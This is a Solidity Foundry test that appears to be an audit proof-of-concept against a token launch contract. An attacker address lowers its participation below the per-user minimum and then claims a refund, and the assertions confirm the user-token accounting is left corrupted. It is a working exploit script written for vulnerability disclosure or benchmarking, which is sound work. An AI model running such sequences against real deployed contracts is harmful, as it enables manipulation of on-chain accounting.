// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_184_L07_r2 is ExhibitHarness {
    bytes32 constant GROUP2 = keccak256("group2");
    bytes32 constant PART1 = keccak256("part1");
    bytes32 constant PART2 = keccak256("part2");
    bytes32 constant USER = keccak256("user");
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("broken_invariant", 1);
        _impact("cond_admin_action", 1);
        _attacker(ATTACKER);
        _measureToken(address(currency));

        _createGroup();
        _fundAttacker();
        _participate();
        _reduceBelowMin();
        _completeAndClaim();
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** 18,
            minTokenAmountPerUser: 500 * 10 ** 18,
            maxTokenAmountPerUser: 3000 * 10 ** 18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP2, address(currency), cfg, settings);
    }

    function _fundAttacker() private {
        vm.prank(admin.addr);
        currency.transfer(ATTACKER, 2000 * 10 ** 18);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP2,
            launchParticipationId: PART1,
            userId: USER,
            userAddress: ATTACKER,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(ATTACKER);
        currency.approve(address(launch), 500 * 10 ** 18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _reduceBelowMin() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP2,
            prevLaunchParticipationId: PART1,
            newLaunchParticipationId: PART2,
            userId: USER,
            userAddress: ATTACKER,
            tokenAmount: 400 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(ATTACKER);
        launch.updateParticipation(req, sig);

        ParticipationInfo memory info = launch.getParticipationInfo(PART2);
        // INVARIANT BROKEN: participation tokenAmount is below minTokenAmountPerUser (500e18)
        assertEq(info.tokenAmount, 400 * 10 ** 18, "tokenAmount not reduced");
        assertLt(info.tokenAmount, 500 * 10 ** 18, "still above min");
        // userTokens accounting is corrupted: should be 400e18 but is 700e18
        assertEq(launch.getUserTokensByLaunchGroup(GROUP2, USER), 700 * 10 ** 18, "userTokens not corrupted");
    }

    function _completeAndClaim() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(GROUP2, LaunchGroupStatus.COMPLETED);

        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP2,
            launchParticipationId: PART2,
            userId: USER,
            userAddress: ATTACKER,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 balBefore = currency.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        launch.claimRefund(req, sig);
        uint256 balAfter = currency.balanceOf(ATTACKER);
        assertEq(balAfter - balBefore, 200 * 10 ** 18, "refund not received");

        // INVARIANT BROKEN persists: user has no active participation but userTokens is still 300e18
        assertEq(launch.getUserTokensByLaunchGroup(GROUP2, USER), 300 * 10 ** 18, "userTokens not corrupted after refund");
        ParticipationInfo memory info = launch.getParticipationInfo(PART2);
        assertEq(info.tokenAmount, 0, "participation not cleared");
    }
}
